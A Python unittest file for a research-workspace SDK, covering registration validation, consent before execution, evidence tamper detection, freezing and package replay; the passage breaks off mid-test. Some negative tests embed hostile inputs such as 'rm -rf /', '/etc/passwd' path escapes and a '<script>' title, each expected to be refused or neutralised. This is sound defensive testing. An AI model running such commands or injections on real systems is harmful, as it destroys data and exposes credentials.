"""RLT-SDK-002: research workspaces, gates W01-W07.

Most tests need no kernel, backend or sandbox: the `evidence` example runs on the SDK alone. Tests of the
kernel, the sandbox and the optional backend skip, saying why, where those are absent.
"""

from __future__ import annotations

import contextlib
import copy
import hashlib
import io
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import threading
import unittest
import zipfile
from pathlib import Path
from unittest import mock

from rlt_sdk import RLT, _pins
from rlt_sdk.workspace import (DEFINITE, FORMATS, TRANSITIONS, Workspace, WorkspaceError, example, export, impact, inspect, ops, replay,
                               schema, validate_registration)
from rlt_sdk.workspace import examples as ex
from rlt_sdk.workspace import model
from rlt_sdk.workspace._io import parse, pretty

OPTIONAL = ("RLT_SDK_OXILEAN_VERIFY", "RLT_SDK_OXILEAN_PROVENANCE", "RLT_SDK_NANODA_PERDECL")
OXI = bool(os.environ.get("RLT_SDK_OXILEAN_VERIFY"))
RV004 = "7afbdb9fbcc2463b354b20d96df6b868f9fd4cd6b4b4c7241e8b38bd5e306b63"


def no_kernel():
    try:
        RLT()
        return None
    except Exception as exc:
        return f"no pinned RLT available ({exc})"


def no_sandbox():
    from rlt_rv.compare.sandbox import IsolationUnavailable, probe
    try:
        probe()
        return None
    except IsolationUnavailable as exc:
        return f"isolation unavailable ({exc})"


KERNEL = no_kernel()


def cli(*args, **env):
    e = {k: v for k, v in os.environ.items()}
    for k, v in env.items():
        e.pop(k, None) if v is None else e.__setitem__(k, v)
    return subprocess.run([sys.executable, "-m", "rlt_sdk", *map(str, args)], capture_output=True, text=True, env=e, timeout=900)


def sha(data) -> str:
    return hashlib.sha256(data).hexdigest()


class Case(unittest.TestCase):
    def setUp(self):
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        self.dir = Path(td.name).resolve()

    def refused(self, code, fn, *a, **k):
        with self.assertRaises(WorkspaceError) as cm:
            fn(*a, **k)
        self.assertEqual(cm.exception.code, code, str(cm.exception))
        return str(cm.exception)

    def make(self, name="evidence", where="ws", upto="reconcile", change=None, **kw):
        """An example workspace taken as far as `upto`."""
        x = self.dir / f"{where}-example"
        example(name, x)
        reg = ex.registration(name)
        if change:
            change(reg)
        ws = Workspace.register(reg, self.dir / where, operator="test")
        steps = ["acquire", "execute", "reconcile", "freeze", "report"]
        for s in steps[: steps.index(upto) + 1 if upto in steps else 0]:
            {"acquire": lambda: ws.acquire(x / "materials"), "execute": lambda: ws.execute(allow_exec=True, **kw), "reconcile": ws.reconcile,
             "freeze": ws.freeze, "report": ws.report}[s]()
        return ws

    def rewrite(self, path: Path, data: bytes):
        os.chmod(path, 0o644)
        path.write_bytes(data)


# ------------------------------------------------------------------ W01
class Registration(Case):
    def setUp(self):
        super().setUp()
        self.reg = ex.registration("arithmetic")

    def bad(self, code, change, name=None):
        reg = copy.deepcopy(ex.registration(name) if name else self.reg)
        change(reg)
        return self.refused(code, validate_registration, reg)

    def test_examples_are_valid_and_consistent_with_their_materials(self):
        for n in ex.NAMES:
            reg = validate_registration(ex.registration(n))
            for a in reg["artifacts"]:
                data = ex.material(n, a["path"])
                if data is None:
                    self.assertEqual((n, a["id"]), ("evidence", "RAW-LOG"))
                else:
                    self.assertEqual((sha(data), len(data)), (a["sha256"], a["bytes"]), a["id"])

    def test_minimal_workspace(self):
        self.reg["artifacts"], self.reg["obligations"] = [], self.reg["obligations"][:1]
        del self.reg["obligations"][0]["spec"]["source"]
        ws = Workspace.register(self.reg, self.dir / "ws")
        self.assertEqual(ws.state, "REGISTERED")
        self.assertEqual(ws.verify()["state"], "REGISTERED")
        self.assertFalse((self.dir / "ws" / "evidence").exists())

    def test_missing_and_duplicate_identifiers(self):
        self.bad("SCHEMA", lambda r: r.pop("id"))
        self.bad("SCHEMA", lambda r: r["obligations"][0].pop("id"))
        self.bad("SCHEMA", lambda r: r.update(id="a b"))
        self.bad("SCHEMA", lambda r: r.update(id="A\n"))
        self.bad("DUPLICATE_ID", lambda r: r["obligations"][1].update(id="OB-PROVE"))
        self.bad("DUPLICATE_ID", lambda r: r["artifacts"][1].update(id="SRC-NOTE"))
        self.bad("DUPLICATE_PATH", lambda r: r["artifacts"][2].update(path="proofs/THIRTY.rlt"))
        self.bad("DUPLICATE_PATH", lambda r: r["artifacts"][2].update(path="proofs/thirty.rlt/x"))
        self.bad("DUPLICATE_ID", lambda r: r.update(parent={"id": r["id"], "registration_sha256": "0" * 64, "reason": "x"}))

    def test_path_escapes(self):
        for p in ("../x", "/etc/passwd", "inputs/../../x", "inputs//x", "inputs/./x", "inputs\\x", "inputs/.hidden", "inputs/x\n", "inputs/-rf",
                  "inputs/" + "a" * 300, "proofs", "workspace.json", "evidence/run-0001/x", "inputs/é"):
            with self.subTest(p):
                with self.assertRaises(WorkspaceError) as cm:
                    reg = copy.deepcopy(self.reg)
                    reg["artifacts"][1]["path"] = p
                    validate_registration(reg)
                self.assertIn(cm.exception.code, ("SCHEMA", "UNSAFE_PATH"))

    def test_malformed_json(self):
        good = pretty(self.reg).decode()
        for what, text in (("duplicate key", good.replace('"title":', '"id": "X", "title":', 1)), ("float", good.replace("300", "300.0", 1)),
                           ("NaN", good.replace("300", "NaN", 1)), ("surrogate", good.replace("Thirty", "\\ud800", 1)), ("truncated", good[:-5]),
                           ("trailing", good + "{}"), ("nesting", "[" * 100000), ("deep", "[" * 70 + "]" * 70), ("latin-1", None), ("empty", "")):
            with self.subTest(what):
                p = self.dir / "r.json"
                p.write_bytes(good.encode("utf-16") if text is None else text.encode())
                self.refused("MALFORMED_JSON", Workspace.register, p, self.dir / "ws")
                self.assertFalse((self.dir / "ws").exists())
        self.refused("SCHEMA", validate_registration, [])

    def test_unknown_fields_and_types(self):
        self.bad("SCHEMA", lambda r: r.update(command="rm -rf /"))
        self.bad("SCHEMA", lambda r: r["obligations"][0].update(argv=["sh"]))
        self.bad("SCHEMA", lambda r: r["obligations"][0]["spec"].update(argv=["sh"]))
        self.bad("SCHEMA", lambda r: r["obligations"][0].update(workflow="RLT-OP-007"))
        self.bad("SCHEMA", lambda r: r["obligations"][0].update(required=1))
        self.bad("SCHEMA", lambda r: r["artifacts"][0].update(bytes=True))
        self.bad("INVALID_BUDGET", lambda r: r["budget"].update(obligation_timeout_seconds=0))
        self.bad("INVALID_BUDGET", lambda r: r["budget"].update(max_artifact_bytes=10))
        self.bad("INVALID_BUDGET", lambda r: r["budget"].update(max_artifact_bytes=1 << 40))

    def test_references(self):
        self.bad("UNKNOWN_REFERENCE", lambda r: r["obligations"][2]["spec"].update(certificate={"artifact": "NOPE"}))
        self.bad("UNKNOWN_REFERENCE", lambda r: r["obligations"][1]["spec"].update(certificate={"obligation": "OB-CONDITIONAL"}))  # registered later
        self.bad("UNKNOWN_REFERENCE", lambda r: r["obligations"][1]["spec"].update(certificate={"obligation": "OB-REPLAY"}))
        self.bad("INVALID_SPEC", lambda r: r["obligations"][1]["spec"].update(certificate={}))
        self.bad("INVALID_SPEC", lambda r: r["obligations"][1]["spec"].update(certificate={"artifact": "CERT", "obligation": "OB-PROVE"}))
        self.bad("INVALID_SPEC", lambda r: r["obligations"][6]["spec"].pop("mode"))  # assumptions are never implicit
        self.bad("INVALID_SPEC", lambda r: r["obligations"][5]["spec"]["bounds"].update(depth=13))
        self.bad("UNKNOWN_REFERENCE", lambda r: r.update(review={"scope": ["NOPE"]}))
        self.bad("INVALID_SPEC", lambda r: r["obligations"][4]["spec"]["permitted_axioms"].append("sorryAx"), "lean")

    def test_expectations_cannot_hide_a_missing_or_negative_result(self):
        self.bad("INVALID_EXPECTATION", lambda r: r["obligations"][0]["expect"].update(native="NOT_VERIFIED"))  # a claim
        for s in ("TIMEOUT", "EXECUTION_ERROR", "PROCESS_ERROR", "NOT_RUN", "PASS", "DIGEST_MISMATCH"):
            self.bad("INVALID_EXPECTATION", lambda r: r["obligations"][3]["expect"].update(native=s))
        self.bad("INVALID_EXPECTATION", lambda r: r["obligations"][0]["expect"]["fields"].update(seconds=1))
        self.bad("INVALID_EXPECTATION", lambda r: r["obligations"][4]["expect"]["fields"].update({"bogus:simple_add": "PASS"}), "lean")
        for f in ("outcome:nanoda:simple_add", "closure:oxilean:simple_add"):
            self.bad("INVALID_EXPECTATION", lambda r: r["obligations"][9]["expect"]["fields"].pop(f), "lean")
            for v in ("ERROR", "NOT_RUN", "TIMEOUT", None, "FAIL"):
                self.bad("INVALID_EXPECTATION", lambda r: r["obligations"][9]["expect"]["fields"].update({f: v}), "lean")
            self.bad("INVALID_EXPECTATION", lambda r: (r["obligations"][9].update(role="control"), r["obligations"][9]["expect"]["fields"].update({f: "NOT_RUN"})), "lean")
        self.bad("INVALID_EXPECTATION", lambda r: r["obligations"][0]["expect"].update(native="INCONCLUSIVE"), "comparison")
        self.bad("NO_OBLIGATION", lambda r: [o.update(required=False) for o in r["obligations"]])

    def test_schemas_are_published_once(self):
        self.assertEqual(sorted(FORMATS), sorted(p.name.removesuffix("-1.schema.json") for p in model._SCHEMAS.iterdir()))
        for n in FORMATS:
            s = schema(n)
            self.assertEqual((s["properties"]["format"]["const"], s["additionalProperties"]), (f"rlt-ws/{n}/1", False))
        repo = Path(__file__).resolve().parents[2] / "spec" / "workspace"
        if repo.is_dir():
            self.assertEqual({p.name: p.read_bytes() for p in repo.glob("*.json")}, {p.name: p.read_bytes() for p in model._SCHEMAS.iterdir()})


# ------------------------------------------------------------------ lifecycle, consent
class Lifecycle(Case):
    def test_registration_executes_and_fetches_nothing(self):
        with mock.patch("subprocess.Popen", side_effect=AssertionError("a process was started")), \
                mock.patch("socket.socket", side_effect=AssertionError("a socket was opened")):
            ws = self.make("comparison", upto="acquire")
        self.assertEqual(ws.state, "ACQUIRED")

    def test_no_execution_without_consent(self):
        ws = self.make(upto="acquire")
        before = sorted(p for p in ws.root.rglob("*"))
        for consent in (False, None, 1, "yes"):
            self.refused("NOT_AUTHORIZED", ws.execute, allow_exec=consent)
        self.assertEqual(before, sorted(p for p in ws.root.rglob("*")))
        c = cli("workspace", "execute", ws.root)
        self.assertEqual((c.returncode, "NOT_AUTHORIZED" in c.stderr), (2, True))

    def test_transitions(self):
        ws = self.make(upto="register")
        self.refused("INVALID_TRANSITION", ws.execute, allow_exec=True)
        self.refused("INVALID_TRANSITION", ws.reconcile)
        self.refused("INVALID_TRANSITION", ws.freeze)
        self.refused("NOT_FROZEN", ws.report)
        self.refused("NOT_FROZEN", export, ws, self.dir / "p.zip")
        ws = self.make(where="w2", upto="execute")
        self.refused("INVALID_TRANSITION", ws.freeze)
        self.assertEqual([e["event"] for e in ws.events], ["register", "acquire", "execute"])
        self.assertEqual(TRANSITIONS["freeze"][0], ("RECONCILED",))

    def test_register_never_overwrites(self):
        ws = self.make(upto="register")
        self.refused("ALREADY_EXISTS", Workspace.register, ex.registration("evidence"), ws.root)
        (self.dir / "link").symlink_to(self.dir / "elsewhere")
        self.refused("ALREADY_EXISTS", Workspace.register, ex.registration("evidence"), self.dir / "link")

    def test_acquire_accepts_only_registered_bytes(self):
        ws = self.make(upto="register")
        m = self.dir / "ws-example" / "materials"
        f = m / "inputs/record/audit.json"
        good = f.read_bytes()
        for data in (good + b" ", good[:-1], b""):
            f.write_bytes(data)
            self.refused("DIGEST_MISMATCH", ws.acquire, m)
            self.assertFalse((ws.root / "inputs").exists(), "a refused acquisition left files")
        f.write_bytes(good)
        self.refused("UNKNOWN_REFERENCE", ws.acquire, files={"NOPE": f})
        r = ws.acquire(files={"AUDIT": f})
        self.assertEqual(r, {"acquired": ["AUDIT"], "missing": ["AUDIT-FORGED", "OBSERVATIONS", "RAW-LOG", "SUMS"]})
        self.refused("ALREADY_EXISTS", ws.acquire, files={"AUDIT": f})
        self.assertEqual(ws.acquire(m)["missing"], ["RAW-LOG"])

    def test_acquire_refuses_links_and_special_files(self):
        ws = self.make(upto="register")
        m = self.dir / "ws-example" / "materials" / "inputs/record"
        (m / "audit.json").rename(m / "real.json")
        (m / "audit.json").symlink_to("real.json")
        self.refused("SYMLINK", ws.acquire, m.parents[1])
        self.refused("SYMLINK", ws.acquire, files={"AUDIT": m / "audit.json"})
        (m / "audit.json").unlink()
        os.mkfifo(m / "audit.json")
        self.refused("NOT_A_FILE", ws.acquire, m.parents[1])
        self.refused("NOT_A_FILE", ws.acquire, files={"AUDIT": m / "audit.json"})

    def test_one_writer(self):
        ws = self.make(upto="acquire")
        from rlt_sdk.workspace._io import locked
        with locked(ws.root):
            self.refused("BUSY", Workspace(ws.root).execute, allow_exec=True)
        other = Workspace(ws.root)
        ws.execute(allow_exec=True)
        self.assertEqual(other.execute(allow_exec=True), "run-0002")  # a stale handle rereads the chain
        self.assertEqual(Workspace(ws.root).reconcile()["overall"]["status"], "OBLIGATIONS_SATISFIED")

    def test_interrupted_run_is_kept_and_carries_no_result(self):
        ws = self.make(upto="acquire")
        with mock.patch.object(ops, "stable_digest", side_effect=KeyboardInterrupt):
            with self.assertRaises(KeyboardInterrupt):
                ws.execute(allow_exec=True)
        self.assertEqual(ws.execute(allow_exec=True), "run-0001")
        d = ws.reconcile()
        self.assertEqual((d["interrupted_runs"], d["overall"]["status"]), (["interrupted-0001"], "OBLIGATIONS_SATISFIED"))
        self.assertEqual([len(o["attempts"]) for o in d["obligations"]], [1, 1, 1])
        ws.freeze()
        self.assertEqual(ws.verify()["state"], "FROZEN")

    def test_a_run_interrupted_after_a_good_one_is_reported(self):
        ws = self.make(upto="execute")
        with mock.patch.object(ops, "stable_digest", side_effect=KeyboardInterrupt):
            with self.assertRaises(KeyboardInterrupt):
                ws.execute(allow_exec=True)
        self.assertEqual(ws.reconcile()["interrupted_runs"], ["interrupted-0001"])
        ws.freeze()

    def test_unattempted_and_partial_runs_are_explicit(self):
        ws = self.make(upto="acquire")
        ws.execute(allow_exec=True, only=["EV-MISSING"])
        d = ws.reconcile()
        self.assertEqual((d["overall"]["status"], d["overall"]["unresolved"]), ("OBLIGATIONS_UNRESOLVED", ["EV-INVENTORY", "EV-FORGED"]))
        row = d["obligations"][0]
        self.assertEqual((row["execution"]["status"], row["native"], row["test_obligation"]["reasons"]), ("NOT_RUN", None, ["not attempted"]))
        self.refused("UNKNOWN_REFERENCE", ws.execute, allow_exec=True, only=["NOPE"])
        self.refused("UNKNOWN_REFERENCE", ws.execute, allow_exec=True, only=[])
        ws.execute(allow_exec=True)
        self.assertEqual(ws.reconcile()["overall"]["status"], "OBLIGATIONS_SATISFIED")
        self.assertEqual(sorted(p.name for p in (ws.root / "results").iterdir()), ["reconciliation-0001.json", "reconciliation-0002.json"])

    def test_another_pin_is_not_executed(self):
        ws = self.make(upto="acquire", change=lambda r: r["pins"].update(rlt_commit="0" * 40))
        self.refused("PIN_MISMATCH", ws.execute, allow_exec=True)


# ------------------------------------------------------------------ W05
class Integrity(Case):
    def test_evidence_example(self):
        ws = self.make()
        d = ws.compute()
        by = {o["id"]: o for o in d["obligations"]}
        self.assertEqual([by[i]["native"] for i in ("EV-INVENTORY", "EV-MISSING", "EV-FORGED")],
                         ["INVENTORY_COMPLETE", "INVENTORY_INCOMPLETE", "INVENTORY_ALTERED"])
        for o in d["obligations"]:  # a digest check is never a proof replay
            self.assertEqual((o["dimensions"]["proof_replay"], o["dimensions"]["source_fidelity"], o["dimensions"]["physical_observation"]),
                             ("NOT_RUN", "NOT_ESTABLISHED", "NOT_ESTABLISHED"))
        self.assertEqual(d["evidence"]["mathematical"], [])
        self.assertEqual([p["status"] for p in d["evidence"]["physical"]], ["RECORDED_NOT_ESTABLISHED"])
        self.assertEqual([a["id"] for a in d["artifacts"] if a["status"] == "MISSING"], ["RAW-LOG"])

    def test_changed_and_removed_artifacts_make_results_stale(self):
        ws = self.make()
        f = ws.root / "inputs/record/observations.csv"
        good = f.read_bytes()
        for what, act in (("changed", lambda: f.write_bytes(good.replace(b"30,1", b"30,2"))), ("grown", lambda: f.write_bytes(good + b"x")), ("removed", f.unlink)):
            with self.subTest(what):
                act()
                self.refused("STALE_RESULT", ws.freeze)
                self.refused("STALE_RESULT", ws.verify)
                row = ws.compute()["obligations"][0]
                self.assertEqual(row["test_obligation"]["status"], "UNRESOLVED")
                self.assertIn("stale: artifact:OBSERVATIONS", row["test_obligation"]["reasons"][0])
        f.write_bytes(good)
        ws.freeze()

    def test_new_run_supersedes_the_reconciliation(self):
        ws = self.make()
        ws.execute(allow_exec=True)
        self.refused("INVALID_TRANSITION", ws.freeze)
        self.refused("STALE_RESULT", ws.reconciliation)

    def test_altered_evidence(self):
        ws = self.make()
        base = ws.root / "evidence/run-0001"
        for rel in ("run.json", "EV-INVENTORY/execution.json", "EV-INVENTORY/native.json"):
            with self.subTest(rel):
                good = (base / rel).read_bytes()
                (base / rel).write_bytes(good.replace(b"MATCH", b"MATCh") if b"MATCH" in good else good + b"\n")
                self.refused("EVIDENCE_ALTERED", ws.compute)
                self.refused("EVIDENCE_ALTERED", ws.freeze)
                (base / rel).unlink()
                with self.assertRaises(WorkspaceError):
                    ws.verify()
                (base / rel).write_bytes(good)
        (base / "EV-INVENTORY" / "extra.txt").write_text("x")
        self.refused("EVIDENCE_ALTERED", ws.verify)
        (base / "EV-INVENTORY" / "extra.txt").unlink()
        shutil.copytree(base, base.parent / "run-0002")  # evidence nobody recorded
        self.refused("EVIDENCE_ALTERED", ws.verify)

    def test_a_consistently_forged_execution_record_is_recomputed(self):
        """Digests repaired all the way up: the verdict still has to follow from the native document."""
        ws = self.make()
        base = ws.root / "evidence/run-0001"
        x = json.loads((base / "EV-FORGED/execution.json").read_text())
        x["native"], x["stable_sha256"] = "INVENTORY_COMPLETE", "0" * 64
        self.reseal(ws, "EV-FORGED", x)
        row = Workspace(ws.root).compute()["obligations"][2]
        self.assertEqual((row["native"], row["test_obligation"]["status"]), ("INVENTORY_ALTERED", "UNRESOLVED"))
        self.assertIn("disagrees with its native document", row["test_obligation"]["reasons"][0])

    def reseal(self, ws, ob, record=None, native=None):
        """What someone with write access could do: rewrite a record and repair every digest above it."""
        base = ws.root / "evidence/run-0001"
        x = record or json.loads((base / ob / "execution.json").read_text())
        if native is not None:
            (base / ob / "native.json").write_bytes(native)
            x["files"] = [{**f, "sha256": sha(native), "bytes": len(native)} if f["path"] == "native.json" else f for f in x["files"]]
        (base / ob / "execution.json").write_bytes(pretty(x))
        run = json.loads((base / "run.json").read_text())
        run["executions"][ob] = sha(pretty(x))
        (base / "run.json").write_bytes(pretty(run))
        prev = None
        for p in sorted((ws.root / "lifecycle").iterdir()):
            e = json.loads(p.read_text())
            if e["event"] == "execute":
                e["binds"] = {"evidence/run-0001/run.json": sha(pretty(run))}
            e["previous"] = prev
            p.write_bytes(pretty(e))
            prev = sha(pretty(e))

    def test_malformed_native_documents_are_refused(self):
        ws = self.make()
        for native in (b"{}", b'{"kind": "inventory", "document": null}', b'{"kind": "inventory", "document": {"artifacts": 3}}', b"[]",
                       b'{"kind": "inventory", "kind": "audit", "document": {}}'):
            with self.subTest(native):
                self.reseal(ws, "EV-INVENTORY", native=native)
                with self.assertRaises(WorkspaceError) as cm:
                    Workspace(ws.root).compute()
                self.assertIn(cm.exception.code, ("NATIVE_MALFORMED", "MALFORMED_JSON"))

    def test_attempts_that_disagree_stay_unresolved(self):
        ws = self.make(upto="execute")
        real = ops._inventory

        def other(*a):
            r = real(*a)
            for x in r.native["document"]["saved_results"].values():
                x["digest"] = "CONSISTENT"
            return r

        with mock.patch.object(ops, "_inventory", other):
            ws.execute(allow_exec=True, only=["EV-FORGED"])
        row = ws.reconcile()["obligations"][2]
        self.assertEqual(row["test_obligation"]["status"], "UNRESOLVED")
        self.assertIn("completed attempts disagree: run-0001, run-0002", row["test_obligation"]["reasons"])

    def test_altered_registration_chain_and_result(self):
        ws = self.make()
        for rel, code in (("specification/registration.json", "REGISTRATION_ALTERED"), ("workspace.json", "REGISTRATION_ALTERED"),
                          ("lifecycle/0002-acquire.json", "CHAIN_BROKEN"), ("results/reconciliation-0001.json", "RESULT_ALTERED")):
            with self.subTest(rel):
                p = ws.root / rel
                good = p.read_bytes()
                p.write_bytes(good.replace(b'"title": "A small', b'"title": "A large') if b"A small" in good else good + b" ")
                self.refused(code, lambda: Workspace(ws.root).verify())
                p.write_bytes(good)
        (ws.root / "lifecycle/0003-execute.json").unlink()
        self.refused("CHAIN_BROKEN", Workspace, ws.root)

    def test_links_inside_a_workspace(self):
        ws = self.make()
        f = ws.root / "inputs/record/audit.json"
        (self.dir / "outside.json").write_bytes(f.read_bytes())
        f.unlink()
        f.symlink_to(self.dir / "outside.json")
        self.refused("SYMLINK", ws.verify)
        self.refused("SYMLINK", ws.freeze)
        ws = self.make(where="w2", upto="acquire")
        (ws.root / "inputs").rename(self.dir / "moved")
        (ws.root / "inputs").symlink_to(self.dir / "moved")
        self.refused("SYMLINK", ws.execute, allow_exec=True)


class Frozen(Case):
    def test_frozen_content_cannot_change(self):
        ws = self.make(upto="report")
        keep = ws._check_freeze()[1]
        for fn in (ws.reconcile, ws.freeze, lambda: ws.acquire(self.dir / "ws-example/materials"), lambda: ws.execute(allow_exec=True)):
            self.refused("FROZEN", fn)
        ws.report()  # derived again: identical, so nothing is written
        self.assertEqual(len(ws.events), 6)
        self.assertFalse(stat.S_IMODE((ws.root / "evidence/run-0001/run.json").stat().st_mode) & 0o222)
        for rel, code in (("inputs/record/audit.json", "FROZEN_FILE_ALTERED"), ("evidence/run-0001/EV-FORGED/native.json", "FROZEN_FILE_ALTERED"),
                          ("checks/procedures.json", "FROZEN_FILE_ALTERED"), ("freeze/manifest.json", "FREEZE_ALTERED"), ("freeze/manifest.sha256", "FREEZE_ALTERED"),
                          ("reports/report.md", "REPORT_ALTERED"), ("reports/report.json", "REPORT_ALTERED")):
            with self.subTest(rel):
                p = ws.root / rel
                good = p.read_bytes()
                self.rewrite(p, good[:-2] + b" \n")
                with self.assertRaises(WorkspaceError) as cm:
                    Workspace(ws.root).verify()
                self.assertIn(cm.exception.code, (code, "MALFORMED_JSON") if rel == "freeze/manifest.json" else (code,))
                self.rewrite(p, good)
        for rel in ("inputs/new.txt", "freeze/new.txt", "evidence/run-0001/new.txt", "new.txt", "reports/new.txt"):
            (ws.root / rel).write_text("x")
            self.refused("REPORT_ALTERED" if rel.startswith("reports") else "UNEXPECTED_FILE", Workspace(ws.root).verify)
            (ws.root / rel).unlink()
        (ws.root / "inputs/record/SHA256SUMS").rename(self.dir / "aside")
        self.refused("FROZEN_FILE_MISSING", Workspace(ws.root).verify)
        (self.dir / "aside").rename(ws.root / "inputs/record/SHA256SUMS")
        self.assertEqual(Workspace(ws.root).verify(expect_manifest=keep)["manifest_expected"], True)

    def test_the_external_digest_detects_a_rewritten_workspace(self):
        ws = self.make(upto="freeze")
        other = self.make(where="w2", upto="freeze", change=lambda r: r.update(title="Rewritten"))
        self.assertTrue(other.verify()["frozen"])  # consistent in itself
        self.refused("MANIFEST_MISMATCH", other.verify, expect_manifest=ws._check_freeze()[1])

    def test_freeze_survives_an_interruption(self):
        ws = self.make()
        with mock.patch.object(Workspace, "_event", side_effect=KeyboardInterrupt):
            with self.assertRaises(KeyboardInterrupt):
                ws.freeze()
        ws = Workspace(ws.root)
        self.assertTrue(ws.frozen)
        self.refused("FROZEN", ws.execute, allow_exec=True)
        self.assertEqual(ws.freeze(), ws._check_freeze()[1])
        self.assertEqual(ws.state, "FROZEN")

    def test_unresolved_work_is_frozen_as_it_is(self):
        ws = self.make(upto="acquire")
        ws.execute(allow_exec=True, only=["EV-MISSING"])
        ws.reconcile()
        ws.freeze()
        r = ws.report()
        self.assertEqual((r["overall"]["status"], [u["id"] for u in r["unresolved"]]), ("OBLIGATIONS_UNRESOLVED", ["EV-INVENTORY", "EV-FORGED"]))
        self.assertIn("OBLIGATIONS_UNRESOLVED", (ws.root / "reports/report.md").read_text())

    def test_unrecorded_files_block_the_freeze(self):
        ws = self.make()
        (ws.root / "results" / "mine.json").write_text("{}")
        self.refused("UNEXPECTED_FILE", ws.freeze)
        (ws.root / "results" / "mine.json").unlink()
        (ws.root / "notes").mkdir()
        (ws.root / "notes" / "x.txt").write_text("x")
        self.refused("UNEXPECTED_FILE", ws.freeze)

    def test_report_text_is_inert(self):
        def change(r):
            r["title"] = "A | table <script>alert(1)</script> [x](javascript:y)\n# heading"
        ws = self.make(upto="report", change=change)
        md = (ws.root / "reports/report.md").read_text()
        self.assertNotIn("<script>", md)
        self.assertNotIn("[x](", md)
        self.assertEqual(sum(line.startswith("# ") for line in md.splitlines()), 1)


# ------------------------------------------------------------------ W06
class Packages(Case):
    def package(self, **kw):
        ws = self.make(upto="report", **kw)
        r = export(ws, self.dir / "p.zip")
        return ws, r

    def test_round_trip_and_independent_replay(self):
        ws, r = self.package()
        self.assertEqual(export(ws, self.dir / "again.zip")["package_sha256"], r["package_sha256"])
        self.refused("ALREADY_EXISTS", export, ws, self.dir / "p.zip")
        self.refused("UNSAFE_PATH", export, ws, ws.root / "p.zip")
        i = inspect(self.dir / "p.zip", expect_manifest=r["freeze_manifest_sha256"])
        self.assertEqual((i["manifest_expected"], i["missing_artifacts"]), (True, ["RAW-LOG"]))
        before = {p: p.read_bytes() for p in ws.root.rglob("*") if p.is_file()}
        d = replay(self.dir / "p.zip", self.dir / "review", allow_exec=True, expect_manifest=r["freeze_manifest_sha256"], operator="reviewer A")
        self.assertEqual((d["status"], d["exit"], d["reviewer"]["overall"]), ("REPRODUCED", 0, "OBLIGATIONS_SATISFIED"))
        self.assertEqual(before, {p: p.read_bytes() for p in ws.root.rglob("*") if p.is_file()})
        rws = Workspace(self.dir / "review/workspace")
        self.assertEqual((rws.doc["role"], {e["role"] for e in rws.events}, rws.state), ("reviewer", {"reviewer"}, "REPORTED"))
        self.assertEqual({o["executed_by"] for o in rws.compute()["obligations"]}, {"reviewer"})
        self.assertEqual({o["executed_by"] for o in ws.compute()["obligations"]}, {"developer"})
        self.assertEqual(rws.registration_sha256, ws.registration_sha256)

    def test_replay_needs_its_own_consent_and_place(self):
        ws, _ = self.package()
        self.refused("NOT_AUTHORIZED", replay, self.dir / "p.zip", self.dir / "review")
        self.assertFalse((self.dir / "review").exists())
        self.refused("NOT_INDEPENDENT", replay, ws.root, ws.root / "review", allow_exec=True)
        self.refused("NOT_INDEPENDENT", replay, ws.root, ws.root.parent, allow_exec=True)
        (self.dir / "full").mkdir()
        (self.dir / "full/x").write_text("x")
        self.refused("ALREADY_EXISTS", replay, ws.root, self.dir / "full", allow_exec=True)
        self.refused("MANIFEST_MISMATCH", replay, self.dir / "p.zip", self.dir / "review", allow_exec=True, expect_manifest="0" * 64)

    def test_the_reviewer_inherits_no_verdict(self):
        """The reviewer's tool disagrees with the developer's record: the replay must say so."""
        self.package()
        real = ops._inventory

        def broken(*a):
            r = real(*a)
            for x in r.native["document"]["artifacts"].values():
                x["status"] = "MISMATCH"
            return r

        with mock.patch.object(ops, "_inventory", broken):
            d = replay(self.dir / "p.zip", self.dir / "review", allow_exec=True)
        self.assertEqual((d["status"], d["exit"], d["reviewer"]["overall"], d["developer"]["overall"]),
                         ("DIFFERS", 1, "OBLIGATIONS_CONTRADICTED", "OBLIGATIONS_SATISFIED"))
        self.assertIn({"field": "native", "developer": "INVENTORY_COMPLETE", "reviewer": "INVENTORY_ALTERED"}, d["rows"][0]["differences"])
        with mock.patch.object(ops, "_inventory", side_effect=OSError("no tool")):
            d = replay(self.dir / "p.zip", self.dir / "review2", allow_exec=True)
        self.assertEqual((d["status"], d["exit"], d["reviewer"]["overall"]), ("INCOMPLETE", 3, "OBLIGATIONS_UNRESOLVED"))
        self.assertEqual({r["status"] for r in d["rows"]}, {"NOT_COMPARABLE"})

    def test_a_reproduced_negative_stays_negative(self):
        def change(r):  # the developer expected the wrong thing
            r["obligations"][0]["expect"]["fields"]["saved_result:AUDIT"] = "INCONSISTENT"
        self.package(change=change)
        d = replay(self.dir / "p.zip", self.dir / "review", allow_exec=True)
        self.assertEqual((d["status"], d["exit"], d["reviewer"]["overall"]), ("REPRODUCED", 1, "OBLIGATIONS_CONTRADICTED"))

    def test_a_contradiction_outranks_an_incomplete_scope(self):
        self.package(change=lambda r: r["obligations"][0]["expect"]["fields"].update({"saved_result:AUDIT": "INCONSISTENT"}))
        d = replay(self.dir / "p.zip", self.dir / "review", allow_exec=True, only=["EV-INVENTORY"])
        self.assertEqual((d["status"], d["exit"], d["reviewer"]["overall"]), ("INCOMPLETE", 1, "OBLIGATIONS_CONTRADICTED"))

    def test_narrow_scope_is_incomplete(self):
        self.package()
        d = replay(self.dir / "p.zip", self.dir / "review", allow_exec=True, only=["EV-INVENTORY"])
        self.assertEqual((d["status"], d["scope"]["complete"], [r["status"] for r in d["rows"]]),
                         ("INCOMPLETE", False, ["REPRODUCED", "OUT_OF_SCOPE", "OUT_OF_SCOPE"]))

    def test_reviewer_supplies_an_artifact_the_developer_lacked(self):
        self.package()
        log = self.dir / "extra/inputs/record/raw.log"
        log.parent.mkdir(parents=True)
        log.write_bytes(b"raw instrument log, deliberately not supplied\n")
        d = replay(self.dir / "p.zip", self.dir / "review", allow_exec=True, artifacts=self.dir / "extra")
        self.assertEqual((d["rows"][1]["status"], d["status"]), ("DIFFERS", "DIFFERS"))

    def repack(self, change, name="bad.zip"):
        with zipfile.ZipFile(self.dir / "p.zip") as z:
            members = {i.filename: z.read(i) for i in z.infolist()}
        members = change(members) or members
        with zipfile.ZipFile(self.dir / name, "w") as z:
            for n, data in members.items():
                z.writestr(n, data)
        return self.dir / name

    def test_altered_packages(self):
        self.package()

        def edit(name, a, b):
            def f(m):
                self.assertIn(a, m[name])
                m[name] = m[name].replace(a, b, 1)
            return f

        for what, code, change in (
                ("artifact", "FROZEN_FILE_ALTERED", edit("workspace/inputs/record/observations.csv", b"30,1", b"30,2")),
